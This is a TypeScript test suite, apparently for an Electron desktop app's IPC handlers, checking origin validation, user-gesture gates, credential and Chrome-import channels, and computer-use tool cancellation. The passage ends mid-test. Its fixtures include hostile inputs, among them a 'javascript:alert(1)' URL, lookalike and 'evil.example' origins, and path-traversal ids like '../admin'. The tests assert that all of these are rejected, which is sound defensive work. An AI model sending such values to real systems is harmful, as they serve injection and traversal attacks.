import { EventEmitter } from 'node:events'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { PASTE_LIMITS } from '@sim/utils/paste'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

vi.mock('electron', () => import('@/test/electron-mock'))

// Stubbed so the gating tests never read the developer's real Chrome profile
// or reach their Keychain — the importer's own behaviour is covered by
// src/main/browser-import.
vi.mock('@/main/browser-import', () => ({
  isChromeImportSupported: vi.fn(() => true),
  listChromeImportProfiles: vi.fn(async () => [{ id: 'Default', label: 'Person 1' }]),
  importChromeCookies: vi.fn(async () => ({ cookiesImported: 3, cookiesSkipped: 1 })),
  importChromePasswords: vi.fn(async () => ({
    passwordsAdded: 2,
    passwordsUpdated: 0,
    passwordsSkipped: 1,
  })),
  continueSignIn: vi.fn(async () => ({
    pending: { site: 'example.com', browserLabel: 'Chrome' },
  })),
  bringSignInBack: vi.fn(async () => ({
    result: { cookiesImported: 2, cookiesSkipped: 0, retired: false },
    handoff: { tabId: 'tab-1', url: 'https://signin.example.com/login' },
    scopeId: 'chat-signin',
  })),
  cancelSignIn: vi.fn(),
  getPendingSignIn: vi.fn(() => null),
  migrateSignIn: vi.fn(),
}))

vi.mock('@/main/browser-search/suggestions', () => ({
  getSearchSuggestions: vi.fn(async () => ['sim ai workflow']),
}))

const { terminalThemeProfile } = vi.hoisted(() => ({
  terminalThemeProfile: {
    id: 'iterm2:ocean',
    name: 'Ocean',
    source: 'iterm2' as const,
    palette: {
      background: '#101010',
      foreground: '#f0f0f0',
      cursor: '#ffffff',
      selectionBackground: '#264f78',
      black: '#000000',
      red: '#cc0000',
      green: '#00cc00',
      yellow: '#cccc00',
      blue: '#0000cc',
      magenta: '#cc00cc',
      cyan: '#00cccc',
      white: '#cccccc',
      brightBlack: '#555555',
      brightRed: '#ff5555',
      brightGreen: '#55ff55',
      brightYellow: '#ffff55',
      brightBlue: '#5555ff',
      brightMagenta: '#ff55ff',
      brightCyan: '#55ffff',
      brightWhite: '#ffffff',
    },
  },
}))

vi.mock('@/main/terminal-themes', () => ({
  findCachedTerminalThemeProfile: vi.fn((profileId: string) =>
    profileId === terminalThemeProfile.id ? terminalThemeProfile : null
  ),
  listTerminalThemeProfiles: vi.fn(async () => [terminalThemeProfile]),
}))

const { mockCoordinator } = vi.hoisted(() => ({
  mockCoordinator: {
    noteFormState: vi.fn(),
    noteFillResult: vi.fn(),
    noteLoginSubmitted: vi.fn(),
    notePasswordTyped: vi.fn(),
    requestPicker: vi.fn(async () => {}),
    noteNavigation: vi.fn(),
    forget: vi.fn(),
    refreshAvailability: vi.fn(),
    showChooser: vi.fn(async () => true),
    listFillOptions: vi.fn(async () => [
      {
        id: 'c1',
        origin: 'https://example.com',
        username: 'ada',
        createdAt: '',
        updatedAt: '',
        source: 'chrome',
      },
    ]),
    fillCredential: vi.fn(async () => true),
  },
}))

vi.mock('@/main/browser-credentials', () => ({
  revealCredential: vi.fn(async () => 'hunter2'),
  copyCredential: vi.fn(async () => true),
  credentialsAvailable: vi.fn(() => true),
  listCredentials: vi.fn(async () => [
    {
      id: 'c1',
      origin: 'https://example.com',
      username: 'ada',
      createdAt: '',
      updatedAt: '',
      source: 'chrome',
    },
  ]),
  forgetCredential: vi.fn(async () => []),
  forgetAllCredentials: vi.fn(async () => []),
  listNeverSaved: vi.fn(async () => []),
  allowSaving: vi.fn(async () => []),
  listAgentSignIns: vi.fn(async () => []),
  revokeAgentSignIn: vi.fn(async () => []),
  clearCredentials: vi.fn(async () => {}),
  initFillCoordinator: vi.fn(() => mockCoordinator),
  fillCoordinator: vi.fn(() => mockCoordinator),
}))

// A browser tab is identified by WebContents, not by URL — the pages it hosts
// are arbitrary websites.
vi.mock('@/main/browser-agent/registry', () => ({
  registerAgentWebContents: vi.fn(),
  isAgentWebContents: vi.fn(
    (contents: { isBrowserTab?: boolean } | null) => contents?.isBrowserTab === true
  ),
}))

import {
  type ComputerUseAppPermission,
  ComputerUseError,
  type DesktopPreferences,
} from '@sim/desktop-bridge'
import type { ComputerUseResult } from '@sim/desktop-bridge/computer-use'
import type { WebContents } from 'electron'
import { clipboard, ipcMain, shell } from 'electron'
import * as browserDriver from '@/main/browser-agent/driver'
import * as browserSession from '@/main/browser-agent/session'
import {
  copyCredential,
  credentialsAvailable,
  forgetAllCredentials,
  forgetCredential,
  listCredentials,
  revealCredential,
} from '@/main/browser-credentials'
import {
  bringSignInBack,
  continueSignIn,
  importChromeCookies,
  importChromePasswords,
  listChromeImportProfiles,
  migrateSignIn,
} from '@/main/browser-import'
import { getSearchSuggestions } from '@/main/browser-search/suggestions'
import { ComputerUseService } from '@/main/computer-use/service'
import { createConfigStore } from '@/main/config'
import { trackInputActivity } from '@/main/input-activity'
import { type IpcDeps, registerIpcHandlers } from '@/main/ipc'
import { LocalFilePermissions } from '@/main/local-file-permissions'
import { LocalFilesystemService } from '@/main/local-filesystem'
import { isLocalPageUrl } from '@/main/local-pages'
import { findCachedTerminalThemeProfile, listTerminalThemeProfiles } from '@/main/terminal-themes'
import { TerminalRegistry } from '@/main/terminal/registry'

const APP = 'https://sim.ai'
const ESC = '\u001b'
const BEL = '\u0007'
const CANONICAL_BROWSER_URL_INPUT =
  'HTTPS://B\u00dcCHER.Example:443/docs/../private?query=sim#result'
const CANONICAL_BROWSER_URL = 'https://xn--bcher-kva.example/private?query=sim#result'
const INVALID_BROWSER_URLS = [
  'https://[',
  'file:///tmp/private',
  `https://docs.example/${'a'.repeat(8_192)}`,
  `https://docs.example/${'\u00e9'.repeat(1_400)}`,
] as const

const DEFAULT_DESKTOP_PREFERENCES: DesktopPreferences = {
  notificationsEnabled: true,
  notificationSounds: true,
  notificationsOnlyWhenUnfocused: true,
  launchAtLogin: false,
  autoDownloadUpdates: true,
  trayEnabled: true,
  browserEnabled: true,
  terminalEnabled: true,
  browserTheme: 'app',
  browserDefaultZoom: 100,
  browserDownloadDirectory: '/tmp/downloads',
  terminalTheme: 'app',
  terminalDefaultZoom: 100,
}

type InputListener = (event: unknown, input: { type: string }) => void

interface FakeSender {
  session?: { fetch: (url: string, init?: RequestInit) => Promise<Response> }
  /** Marks a sender the mocked registry recognises as a browser tab. */
  isBrowserTab?: boolean
  isDestroyed?: () => boolean
  on?: (channel: string, listener: InputListener) => void
}

type Handler = (
  event: {
    senderFrame: { url: string; executeJavaScript?: (source: string) => Promise<unknown> } | null
    sender?: FakeSender
  },
  ...args: unknown[]
) => unknown

function collectHandlers() {
  const invoke = new Map<string, Handler>()
  const on = new Map<string, Handler>()
  for (const [channel, handler] of vi.mocked(ipcMain.handle).mock.calls) {
    invoke.set(channel as string, handler as Handler)
  }
  for (const [channel, handler] of vi.mocked(ipcMain.on).mock.calls) {
    on.set(channel as string, handler as Handler)
  }
  return { invoke, on }
}

/**
 * A sender registered with the main-process input tracker, so a test can grant
 * it a real gesture with `press`. User activation is no longer read out of the
 * renderer, so a fixture cannot fake it by stubbing `executeJavaScript`.
 */
function trackedSender() {
  const listeners: InputListener[] = []
  const sender = {
    session: {
      fetch: vi.fn(async () => {
        throw new Error('not authorized')
      }),
    },
    isDestroyed: () => false,
    on: (channel: string, listener: InputListener) => {
      if (channel === 'input-event') listeners.push(listener)
    },
  }
  trackInputActivity(sender as unknown as WebContents)
  return {
    sender,
    /** Delivers one real click, satisfying both input-recency gates. */
    press: () => {
      for (const listener of listeners) listener({}, { type: 'mouseDown' })
    },
  }
}

const rejectedSender = () => trackedSender().sender
const localPageSender = rejectedSender()
const appSender = rejectedSender()
const evilSender = rejectedSender()
const activeSender = trackedSender()
const activeChooserSender = trackedSender()
const localPageEvent = {
  senderFrame: { url: 'sim-shell://pages/offline.html?kind=dns&detail=probe' },
  sender: localPageSender,
}
const appEvent = { senderFrame: { url: `${APP}/workspace/ws1` }, sender: appSender }
const activeAppEvent = {
  senderFrame: { url: `${APP}/workspace/ws1` },
  sender: activeSender.sender,
}
/** Same origin, but the main process has never seen this renderer get input. */
const inactiveAppEvent = {
  senderFrame: { url: `${APP}/workspace/ws1` },
  sender: rejectedSender(),
}
const evilEvent = { senderFrame: { url: 'https://evil.example/page' }, sender: evilSender }
const _arbitraryFileEvent = {
  senderFrame: { url: 'file:///Users/example/private.html' },
  sender: localPageSender,
}
/** The chooser anchors a native menu, so it needs a sender with a window. */
const FAKE_WINDOW = { id: 'main-window' }
const _activeChooserEvent = {
  senderFrame: { url: `${APP}/workspace/ws1` },
  sender: activeChooserSender.sender,
}

describe('registerIpcHandlers', () => {
  let deps: IpcDeps
  const computerRoots: string[] = []

  beforeEach(() => {
    // Frozen so the input-recency windows cannot lapse mid-test: the gates read
    // wall-clock, and a loaded machine pausing between this press and an
    // assertion would flip them closed for reasons unrelated to the test.
    vi.useFakeTimers()
    activeSender.press()
    activeChooserSender.press()
    vi.mocked(ipcMain.handle).mockClear()
    vi.mocked(ipcMain.on).mockClear()
    vi.mocked(shell.openExternal).mockClear()
    vi.mocked(listChromeImportProfiles).mockClear()
    vi.mocked(importChromeCookies).mockClear()
    vi.mocked(importChromePasswords).mockClear()
    vi.mocked(getSearchSuggestions).mockClear()
    vi.mocked(findCachedTerminalThemeProfile).mockClear()
    vi.mocked(listTerminalThemeProfiles).mockClear()
    vi.mocked(credentialsAvailable).mockClear()
    vi.mocked(listCredentials).mockClear()
    vi.mocked(forgetCredential).mockClear()
    vi.mocked(forgetAllCredentials).mockClear()
    vi.mocked(revealCredential).mockClear()
    vi.mocked(copyCredential).mockClear()
    mockCoordinator.noteFormState.mockClear()
    mockCoordinator.showChooser.mockClear()
    mockCoordinator.listFillOptions.mockClear()
    mockCoordinator.fillCredential.mockClear()
    const localFilesystem = new LocalFilesystemService({
      chooseDirectory: vi.fn(async () => null),
    })
    deps = {
      browserProfileReady: () => true,
      appOrigin: () => APP,
      getExecutorDevice: () => null,
      platform: 'darwin',
      osVersion: '15.0',
      allowHttpLocalhost: () => false,
      accountDataAvailable: () => true,
      isLocalPageUrl,
      retryLoad: vi.fn(),
      expectSignOut: vi.fn(),
      beginOAuthConnect: vi.fn(async () => true),
      prepareSourceConnect: vi.fn(() => 's'.repeat(32)),
      cancelSourceConnect: vi.fn(() => true),
      localFilesystem,
      localFilePermissions: new LocalFilePermissions(localFilesystem),
      terminal: new TerminalRegistry(),
      scopeEvents: {
        activateBrowser: vi.fn(),
        activateTerminal: vi.fn(),
        sendBrowser: vi.fn(),
        sendTerminal: vi.fn(),
      },
      settings: {
        getPreferences: vi.fn(() => DEFAULT_DESKTOP_PREFERENCES),
        getStoredPreferences: vi.fn(() => DEFAULT_DESKTOP_PREFERENCES),
        setPreference: vi.fn(),
        setBrowserSearchSuggestionsEnabled: vi.fn(),
        setFullFileAccess: vi.fn(),
        setPreventSleepWhileRunning: vi.fn(),
        setMeetingShortcut: vi.fn(() => DEFAULT_DESKTOP_PREFERENCES),
        setMeetingSpeakerNames: vi.fn(() => DEFAULT_DESKTOP_PREFERENCES),
        setQuickChatShortcut: vi.fn(),
        setAppearancePreference: vi.fn(),
        setBrowserDefaultZoom: vi.fn(),
        setTerminalDefaultZoom: vi.fn(),
        selectTerminalProfile: vi.fn(),
        chooseBrowserDownloadDirectory: vi.fn(async () => DEFAULT_DESKTOP_PREFERENCES),
        notify: vi.fn(() => true),
        applySystemPreferences: vi.fn(),
      },
      getWindowState: vi.fn(() => ({ isFullScreen: true })),
      getWindowForContents: vi.fn(() => FAKE_WINDOW as never),
      browserPanel: {
        activateScope: vi.fn(),
        setBounds: vi.fn(),
        setFocused: vi.fn(),
        captureSnapshot: vi.fn(async () => ({
          dataUrl: 'data:image/png;base64,c2lt',
          tabId: 'tab-1',
          zoomPercent: 100,
          scopeId: 'chat-a',
        })),
        setOccluded: vi.fn(() => true),
      },
      updates: {
        getState: vi.fn(() => ({ status: 'ready' as const, version: '1.2.3' })),
        check: vi.fn(),
        install: vi.fn(),
      },
      server: {
        open: vi.fn(),
        getConfiguration: vi.fn(() => ({ origin: APP, defaultOrigin: APP, isSimCloud: true })),
        setOrigin: vi.fn(async () => ({ ok: true as const, origin: APP, unchanged: true })),
      },
    }
    registerIpcHandlers(deps)
  })

  afterEach(() => {
    vi.useRealTimers()
    for (const root of computerRoots.splice(0)) rmSync(root, { recursive: true, force: true })
  })

  it.each([
    'terminal-themes:list-profiles',
    'computer-use:execute-tool',
    'browser-import:all',
    'browser-import:continue-sign-in',
    'browser-import:bring-sign-in-back',
    'browser-import:cancel-sign-in',
    'browser-import:pending-sign-in',
    'browser-credentials:import',
    'browser-credentials:copy',
  ])('registers no handler on Windows for %s, which that shell does not ship', (channel) => {
    expect(collectHandlers().invoke.has(channel) || collectHandlers().on.has(channel)).toBe(true)
    vi.mocked(ipcMain.handle).mockClear()
    vi.mocked(ipcMain.on).mockClear()

    registerIpcHandlers({ ...deps, platform: 'win32' })

    const { invoke, on } = collectHandlers()
    expect(invoke.has(channel) || on.has(channel)).toBe(false)
  })

  it.each([
    ['14.1', 'absent'],
    ['14.2', 'present'],
  ])('records meetings on macOS %s (%s), only for a click in Sim itself', async (version) => {
    const record = vi.fn(async () => ({ ok: true }))
    vi.mocked(ipcMain.handle).mockClear()
    const meetings = { record } as unknown as IpcDeps['meetings']
    registerIpcHandlers({ ...deps, osVersion: version, meetings })

    const start = collectHandlers().invoke.get('meetings:start')
    if (version === '14.1') {
      expect(start).toBeUndefined()
      return
    }
    const input = { organizationId: 'org-1' }
    const refused = { ok: false, reason: 'failed' }
    for (const event of [evilEvent, localPageEvent, inactiveAppEvent]) {
      expect(await start?.(event, input)).toEqual(refused)
    }
    expect(await start?.(activeAppEvent, { organizationId: '../admin' })).toEqual(refused)
    expect(record).not.toHaveBeenCalled()
    expect(await start?.(activeAppEvent, input)).toEqual({ ok: true })
  })

  it('keeps password reveal on Windows while copy and import are withheld', () => {
    vi.mocked(ipcMain.handle).mockClear()
    vi.mocked(ipcMain.on).mockClear()
    registerIpcHandlers({ ...deps, platform: 'win32' })

    expect(collectHandlers().invoke.has('browser-credentials:reveal')).toBe(true)
  })

  it('opens validated external URLs only after recent user input', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('desktop:open-external')
    const activeUntrustedEvent = {
      senderFrame: evilEvent.senderFrame,
      sender: activeSender.sender,
    }

    expect(await handler?.(evilEvent, 'https://docs.sim.ai')).toBe(false)
    expect(await handler?.(activeUntrustedEvent, 'https://docs.sim.ai')).toBe(true)
    expect(await handler?.(activeAppEvent, 'javascript:alert(1)')).toBe(false)
    expect(await handler?.(activeAppEvent, 42)).toBe(false)
    expect(shell.openExternal).toHaveBeenCalledTimes(1)
  })

  it('opens microphone privacy settings only for an activated trusted app origin', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('desktop:open-microphone-settings')

    expect(await handler?.(evilEvent)).toBe(false)
    expect(await handler?.(appEvent)).toBe(false)
    const hasPrivacySettings = process.platform === 'darwin' || process.platform === 'win32'
    expect(await handler?.(activeAppEvent)).toBe(hasPrivacySettings)
    expect(shell.openExternal).toHaveBeenCalledTimes(hasPrivacySettings ? 1 : 0)
  })

  it('restricts the OAuth connect handoff to an activated app origin', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('desktop:oauth-connect')
    expect(await handler?.(evilEvent, 'slack')).toBe(false)
    expect(await handler?.(localPageEvent, 'slack')).toBe(false)
    expect(await handler?.(appEvent, 'slack')).toBe(false)
    expect(deps.beginOAuthConnect).not.toHaveBeenCalled()
    expect(await handler?.(activeAppEvent, 42)).toBe(false)
    expect(await handler?.(activeAppEvent, 'slack')).toBe(true)
    expect(deps.beginOAuthConnect).toHaveBeenCalledWith('slack', {})

    // Connects carry workspace/credential or exact-draft scope; malformed
    // scopes (wrong types, unsafe ids) are rejected before the handoff.
    expect(
      await handler?.(activeAppEvent, 'slack', {
        workspaceId: 'ws1',
        credentialId: 'cred_1',
        draftId: 'draft_1',
        chatAttemptId: 'attempt_1',
      })
    ).toBe(true)
    expect(deps.beginOAuthConnect).toHaveBeenCalledWith('slack', {
      workspaceId: 'ws1',
      credentialId: 'cred_1',
      draftId: 'draft_1',
      chatAttemptId: 'attempt_1',
    })
    expect(await handler?.(activeAppEvent, 'slack', { workspaceId: 'ws/../evil' })).toBe(false)
    expect(await handler?.(activeAppEvent, 'slack', { draftId: '../wrong' })).toBe(false)
    expect(await handler?.(activeAppEvent, 'slack', { chatAttemptId: '../wrong' })).toBe(false)
    expect(await handler?.(activeAppEvent, 'slack', 'not-an-object')).toBe(false)
  })

  it('restricts local filesystem access to the app origin', async () => {
    const { invoke } = collectHandlers()
    expect(
      await invoke.get('desktop:local-filesystem')?.(evilEvent, { operation: 'list_mounts' })
    ).toMatchObject({ ok: false, code: 'ACCESS_DENIED' })
    expect(
      await invoke.get('desktop:local-filesystem')?.(appEvent, { operation: 'list_mounts' })
    ).toEqual({ ok: true, data: { mounts: [] } })
  })

  it('gates account-bearing browser, terminal, and filesystem APIs during recovery', async () => {
    deps.accountDataAvailable = () => false
    const { invoke } = collectHandlers()
    const localFilesystemHandle = vi.spyOn(deps.localFilesystem, 'handle')
    const terminalRestore = vi.spyOn(deps.terminal, 'restoreScope')

    await expect(
      invoke.get('desktop:local-filesystem')?.(appEvent, { operation: 'list_mounts' })
    ).resolves.toMatchObject({ ok: false, code: 'ACCESS_DENIED' })
    await expect(invoke.get('browser-credentials:list')?.(appEvent)).resolves.toEqual([])
    await expect(invoke.get('terminal:restore-scope')?.(appEvent, 'chat-a')).resolves.toEqual({
      tabs: [],
      activeTerminalId: null,
    })

    expect(localFilesystemHandle).not.toHaveBeenCalled()
    expect(listCredentials).not.toHaveBeenCalled()
    expect(terminalRestore).not.toHaveBeenCalled()
  })

  it('refuses a surface API once that surface is switched off', async () => {
    deps.settings.getStoredPreferences = vi.fn(() => ({
      ...DEFAULT_DESKTOP_PREFERENCES,
      terminalEnabled: false,
    }))
    const { invoke } = collectHandlers()

    await expect(invoke.get('terminal-themes:list-profiles')?.(appEvent)).resolves.toEqual([])
    expect(listTerminalThemeProfiles).not.toHaveBeenCalled()
  })

  it('requires an active user gesture for granting or revoking folder access', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('desktop:local-filesystem')

    expect(await handler?.(inactiveAppEvent, { operation: 'mount_directory' })).toMatchObject({
      ok: false,
      code: 'ACCESS_DENIED',
      error: expect.stringContaining('explicit user click'),
    })
    expect(await handler?.(activeAppEvent, { operation: 'mount_directory' })).toMatchObject({
      ok: true,
      data: { cancelled: true, mount: null },
    })
    expect(
      await handler?.(inactiveAppEvent, { operation: 'reveal_mount', uri: 'localfs://mount-1/' })
    ).toMatchObject({
      ok: false,
      code: 'ACCESS_DENIED',
      error: expect.stringContaining('explicit user click'),
    })
  })

  it('requires server authorization for every privileged filesystem tool request', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('desktop:local-filesystem')
    const handle = vi.spyOn(deps.localFilesystem, 'handle')

    expect(
      await handler?.(appEvent, {
        operation: 'read',
        uri: 'localfs://mount-1/README.md',
        requestId: 'tool-1',
      })
    ).toMatchObject({
      ok: false,
      code: 'ACCESS_DENIED',
      error: expect.stringContaining('authorized pending Copilot tool call'),
    })
    expect(handle).not.toHaveBeenCalled()

    const fetchAuthorization = vi.fn(async () =>
      Response.json({
        chatId: 'chat-1',
        toolName: 'read',
        args: { path: 'user-local/Project--mount-1/README.md' },
      })
    )
    const authorizedEvent = {
      senderFrame: { url: `${APP}/workspace/ws1` },
      sender: { session: { fetch: fetchAuthorization } },
    }
    vi.spyOn(deps.localFilesystem, 'isAuthorizedClientToolRequest').mockReturnValueOnce(true)
    handle.mockResolvedValueOnce({ ok: true, data: { forgotten: false } })

    await expect(
      handler?.(authorizedEvent, {
        operation: 'read',
        uri: 'localfs://mount-1/README.md',
        requestId: 'tool-1',
      })
    ).resolves.toEqual({ ok: true, data: { forgotten: false } })
    expect(fetchAuthorization).toHaveBeenCalledWith(
      `${APP}/api/desktop/tool/authorize`,
      expect.objectContaining({
        method: 'POST',
        credentials: 'include',
        body: JSON.stringify({ toolCallId: 'tool-1', claim: true }),
      })
    )
  })

  it('registers every channel the preload bridge invokes or sends', () => {
    // The two files share ~20 channel names as bare string literals with
    // nothing tying them together, so a typo on either side is a silently dead
    // feature that type-checks, lints, and ships.
    const { invoke, on } = collectHandlers()
    const registered = new Set([...invoke.keys(), ...on.keys()])
    const preloadSource = readFileSync(
      fileURLToPath(new URL('../preload/index.ts', import.meta.url)),
      'utf8'
    )
    const used = [
      ...new Set(
        [...preloadSource.matchAll(/ipcRenderer\.(?:invoke|send)\(\s*'([^']+)'/g)].map(
          (match) => match[1]
        )
      ),
    ]

    expect(used.length).toBeGreaterThan(0)
    expect(used.filter((channel) => !registered.has(channel))).toEqual([])
  })

  it('compares the sender by parsed origin, not by prefix', async () => {
    const { invoke } = collectHandlers()
    const handler = invoke.get('desktop:settings:get')

    // A lookalike host is a prefix of the app origin, so a `startsWith` gate
    // is one missing trailing slash away from admitting it.
    const lookalike = { senderFrame: { url: `${APP}.evil.example/workspace/ws1` } }
    expect(await handler?.(lookalike)).toBeNull()

    // Origin equality also normalizes the default port, which a prefix
    // comparison rejects even though it is the same origin.
    const explicitPort = { senderFrame: { url: 'https://sim.ai:443/workspace/ws1' } }
    expect(await handler?.(explicitPort)).toMatchObject({ notificationsEnabled: true })
  })

  function computerFixture() {
    const root = mkdtempSync(join(tmpdir(), 'computer-ipc-'))
    computerRoots.push(root)
    const config = createConfigStore(join(root, 'settings.json'))
    config.set('computerUseEnabled', true)
    config.set('computerUseAskForApps', true)
    const status: ComputerUseResult = {
      kind: 'status',
      platform: 'darwin',
      accessibility: true,
      screenRecording: true,
    }
    const native = {
      request: vi.fn(async (method: string): Promise<ComputerUseResult> =>
        method === 'list_apps' ? { kind: 'apps', apps: [] } : status
      ),
      stop: vi.fn(),
      restartIfIdle: vi.fn(() => true),
    }
    const approveApp = vi.fn(
      async (_app: ComputerUseAppPermission, _signal: AbortSignal): Promise<'once' | 'deny'> =>
        'once'
    )
    const service = new ComputerUseService({
      config,
      native,
      supported: true,
      approveApp,
      confirmAppCommand: vi.fn(async () => true),
      onActivity: vi.fn(),
    })
    deps.computerUse = service
    const cancel = vi.spyOn(service, 'cancel')
    const execute = collectHandlers().invoke.get('computer-use:execute-tool')
    if (!execute) throw new Error('Computer use handler was not registered')
    return { native, approveApp, status, cancel, execute }
  }

  function computerSender(fetch: (url: string, init?: RequestInit) => Promise<Response>) {
    const sender = Object.assign(new EventEmitter(), {
      session: { fetch },
      isDestroyed: () => false,
    })
    return { sender, senderFrame: { url: `${APP}/workspace/ws1` } }
  }

  function computerAuthorization(args: Record<string, unknown> = { action: 'status' }) {
    return Response.json({ chatId: 'computer-chat', toolName: 'computer', args })
  }

  function expectComputerListenersRemoved(sender: EventEmitter) {
    for (const event of ['destroyed', 'render-process-gone', 'did-start-navigation'])
      expect(sender.listenerCount(event)).toBe(0)
  }

  it('preserves native pre-dispatch certainty in serializable IPC data', async () => {
    const { native, execute } = computerFixture()
    const error = {
      code: 'activation_required',
      message: 'Activate and observe the app first.',
      dispatchState: 'not_started' as const,
    }
    native.request.mockRejectedValueOnce(new ComputerUseError(error))
    const owner = computerSender(vi.fn(async () => computerAuthorization()))
    const result = await execute(owner, 'sim_tool_safe_failure', { action: 'status' })
    expect(structuredClone(result)).toEqual({ kind: 'error', error })
    expectComputerListenersRemoved(owner.sender)
  })

  async function executeStateWithNodeState(options?: { nodeState: boolean }) {
    const { native, execute } = computerFixture()
    native.request.mockImplementation(async (method: string) =>
      method === 'get_app_state'
        ? {
            kind: 'state',
            bundleId: 'com.example.Fixture',
            snapshotId: 's1',
            windowId: '1',
            windows: [],
            nodes: [
              { elementId: 'e1', role: 'AXRow', actions: [], selected: true, expanded: true },
            ],
            truncated: false,
          }
        : { kind: 'apps', apps: [] }
    )
    const owner = computerSender(
      vi.fn(async () =>
        computerAuthorization({ action: 'get_app_state', bundleId: 'com.example.Fixture' })
      )
    )
    const result = await execute(owner, 'sim_tool_node_state', { action: 'status' }, options)
    return (result as { nodes: Record<string, unknown>[] }).nodes[0]
  }

  it('leaves node selection state out for a web app that did not ask for it', async () => {
    expect(await executeStateWithNodeState()).toEqual({
      elementId: 'e1',
      role: 'AXRow',
      actions: [],
    })
  })

  it('sends node selection state to a web app that parses it', async () => {
    expect(await executeStateWithNodeState({ nodeState: true })).toEqual({
      elementId: 'e1',
      role: 'AXRow',
      actions: [],
      selected: true,
      expanded: true,
    })
  })

  it('does not label an unstructured native failure as safely undispatched', async () => {
    const { native, execute } = computerFixture()
    native.request.mockRejectedValueOnce(new Error('Helper disconnected after input.'))
    const owner = computerSender(vi.fn(async () => computerAuthorization()))
    await expect(execute(owner, 'sim_tool_unknown_failure', { action: 'status' })).rejects.toThrow(
      'Helper disconnected'
    )
    expectComputerListenersRemoved(owner.sender)
  })

  it.each(['destroyed', 'render-process-gone', 'did-start-navigation'])(
    'cancels authorization pending on owning renderer %s',
    async (eventName) => {
      const { native, cancel, execute } = computerFixture()
      let finishAuthorization: (response: Response) => void = () => {}
      const owner = computerSender(
        vi.fn(
          () =>
            new Promise<Response>((resolve) => {
              finishAuthorization = resolve
            })
        )
      )
      const pending = execute(owner, 'owner-tool', { action: 'status' })
      const rejected = expect(pending).rejects.toThrow('stopped')
      owner.sender.emit(eventName, {}, `${APP}/reload`, false, true)
      owner.sender.emit('destroyed')
      expect(cancel).toHaveBeenCalledExactlyOnceWith('owner-tool')
      finishAuthorization(computerAuthorization())
      await rejected
      expect(native.request).not.toHaveBeenCalled()
      expectComputerListenersRemoved(owner.sender)
    }
  )

  it.each(['destroyed', 'render-process-gone', 'did-start-navigation'])(
    'stops native work on owning renderer %s',
    async (eventName) => {
      const { native, cancel, execute } = computerFixture()
      let rejectNative: (error: Error) => void = () => {}
      native.request.mockImplementation(
        () =>
          new Promise<ComputerUseResult>((_resolve, reject) => {
            rejectNative = reject
          })
      )
      native.stop.mockImplementation(() => rejectNative(new Error('native stopped')))
      const owner = computerSender(vi.fn(async () => computerAuthorization()))
      const pending = execute(owner, 'active-tool', { action: 'status' })
      const rejected = expect(pending).rejects.toThrow('stopped')
      await vi.waitFor(() => expect(native.request).toHaveBeenCalledOnce())
      owner.sender.emit(eventName, {}, `${APP}/reload`, false, true)
      owner.sender.emit('destroyed')
      await rejected
      expect(cancel).toHaveBeenCalledExactlyOnceWith('active-tool')
      expect(native.stop).toHaveBeenCalledOnce()
      expectComputerListenersRemoved(owner.sender)
    }
  )

  it('aborts the app approval when its renderer crashes', async () => {
    const { native, approveApp, execute } = computerFixture()
    approveApp.mockImplementation(
      (_app, signal) =>
        new Promise((resolve) => {
          signal.addEventListener('abort', () => resolve('deny'), { once: true })
        })
    )
    const owner = computerSender(
      vi.fn(async () =>
        computerAuthorization({
          action: 'activate_app',
          bundleId: 'com.example.Fixture',
        })
      )
    )
    const pending = execute(owner, 'approval-tool', { action: 'status' })
    const rejected = expect(pending).rejects.toThrow('stopped')
    await vi.waitFor(() => expect(approveApp).toHaveBeenCalledOnce())
    owner.sender.emit('render-process-gone')
    await rejected
    expect(native.request.mock.calls.map(([method]) => method)).toEqual(['list_apps'])
    expectComputerListenersRemoved(owner.sender)
  })

  it('canceling another renderer admission leaves the active owner running', async () => {
    const { native, status, cancel, execute } = computerFixture()
    let finishNative: (result: ComputerUseResult) => void = () => {}
    native.request.mockImplementation(
      () =>
        new Promise<ComputerUseResult>((resolve) => {
          finishNative = resolve
        })
    )
    const owner = computerSender(vi.fn(async () => computerAuthorization()))
    const active = execute(owner, 'active-tool', { action: 'status' })
    await vi.waitFor(() => expect(native.request).toHaveBeenCalledOnce())
    let finishAuthorization: (response: Response) => void = () => {}
    const other = computerSender(
      vi.fn(
        () =>
          new Promise<Response>((resolve) => {
            finishAuthorization = resolve
          })
      )
    )
    const pending = execute(other, 'other-tool', { action: 'status' })
    const rejected = expect(pending).rejects.toThrow('stopped')
    other.sender.emit('render-process-gone')
    expect(cancel).toHaveBeenCalledExactlyOnceWith('other-tool')
    expect(native.stop).not.toHaveBeenCalled()
    finishAuthorization(computerAuthorization())
    await rejected
    finishNative(status)
    await expect(active).resolves.toEqual(status)
    expect(native.request).toHaveBeenCalledOnce()
    expectComputerListenersRemoved(owner.sender)
    expectComputerListenersRemoved(other.sender)
  })

  it('keeps native work through SPA/subframe navigation and releases listeners on success', async () => {
    const { native, status, cancel, execute } = computerFixture()
    let finishNative: (result: ComputerUseResult) => void = () => {}
    native.request.mockImplementation(
      () =>
        new Promise<ComputerUseResult>((resolve) => {
          finishNative = resolve
        })
    )
    const owner = computerSender(vi.fn(async () => computerAuthorization()))
    const pending = execute(owner, 'navigation-tool', { action: 'status' })
    await vi.waitFor(() => expect(native.request).toHaveBeenCalledOnce())
    owner.sender.emit('did-start-navigation', {}, `${APP}/another-chat`, true, true)
    owner.sender.emit('did-start-navigation', {}, 'https://example.com', false, false)
    expect(cancel).not.toHaveBeenCalled()
    finishNative(status)
    await expect(pending).resolves.toEqual(status)
    expectComputerListenersRemoved(owner.sender)
    owner.sender.emit('destroyed')
    expect(cancel).not.toHaveBeenCalled()
  })

  it('releases owner listeners after authorization failure', async () => {
    const { native, cancel, execute } = computerFixture()
    const owner = computerSender(vi.fn(async () => new Response(null, { status: 403 })))
    await expect(execute(owner, 'denied-tool', { action: 'status' })).rejects.toThrow('authorized')
    expectComputerListenersRemoved(owner.sender)
    owner.sender.emit('render-process-gone')
    expect(cancel).not.toHaveBeenCalled()
    expect(native.request).not.toHaveBeenCalled()
  })

  it('restricts browser-agent tool execution to the app origin and known tools', async () => {
    const { invoke } = collectHandlers()
